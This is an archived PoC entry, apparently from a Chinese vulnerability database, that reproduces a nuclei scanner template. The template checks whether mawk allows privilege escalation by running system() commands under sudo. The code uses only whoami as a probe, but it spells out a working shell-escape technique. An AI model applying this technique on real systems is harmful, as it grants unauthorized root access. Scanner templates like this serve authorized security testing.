---
title: 'privesc-mawk: mawk - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: mawk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-mawk.yaml
biupoc_url: https://poc.biu.life/ti/-AvlPwHUF2e2Q4rg2rjT2GU-FKEXpY8g9yVBsCs2tWVY04N622x6LT_67tyCGmdAeN62WOpFnkhBjP02hQ
references:
- https://gtfobins.org/gtfobins/mawk/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/mawk.html
- https://blog.certcube.com/suid-executables-linux-privilege-escalation/
- https://mygit.osfipin.com/release/139076779
- https://github.com/MAWK0235/CVE-2024-24402
---

# privesc-mawk: mawk - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-AvlPwHUF2e2Q4rg2rjT2GU-FKEXpY8g9yVBsCs2tWVY04N622x6LT_67tyCGmdAeN62WOpFnkhBjP02hQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mawk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

mawk is an efficient and fast implementation of the AWK programming language. It is designed to be smaller and faster than the original AWK implementation, making it suitable for large data processing tasks. mawk is commonly used for text processing and pattern scanning in shell scripts and command-line environments.

## PoC

```yaml
id: privesc-mawk

info:
  name: mawk - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    mawk is an efficient and fast implementation of the AWK programming language. It is designed to be smaller and faster than the original AWK implementation, making it suitable for large data processing tasks. mawk is commonly used for text processing and pattern scanning in shell scripts and command-line environments.
  reference:
    - https://gtfobins.github.io/gtfobins/mawk/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,mawk,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      mawk 'BEGIN {system("whoami")}'

  - engine:
      - sh
      - bash
    source: |
      sudo mawk 'BEGIN {system("whoami")}'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502203f783ca6763496591d9cf18dbe228213ac61e5a09e4dc0496e74f77f2fca085e022100f5dee73274c1e09c4f6b92bda070459bfdd5bb87eaf2ee1207af09e9432005e5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-mawk-mawk-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-mawk-mawk-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-mawk.yaml
- https://gtfobins.org/gtfobins/mawk/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/mawk.html
- https://blog.certcube.com/suid-executables-linux-privilege-escalation/
- https://mygit.osfipin.com/release/139076779
- https://github.com/MAWK0235/CVE-2024-24402
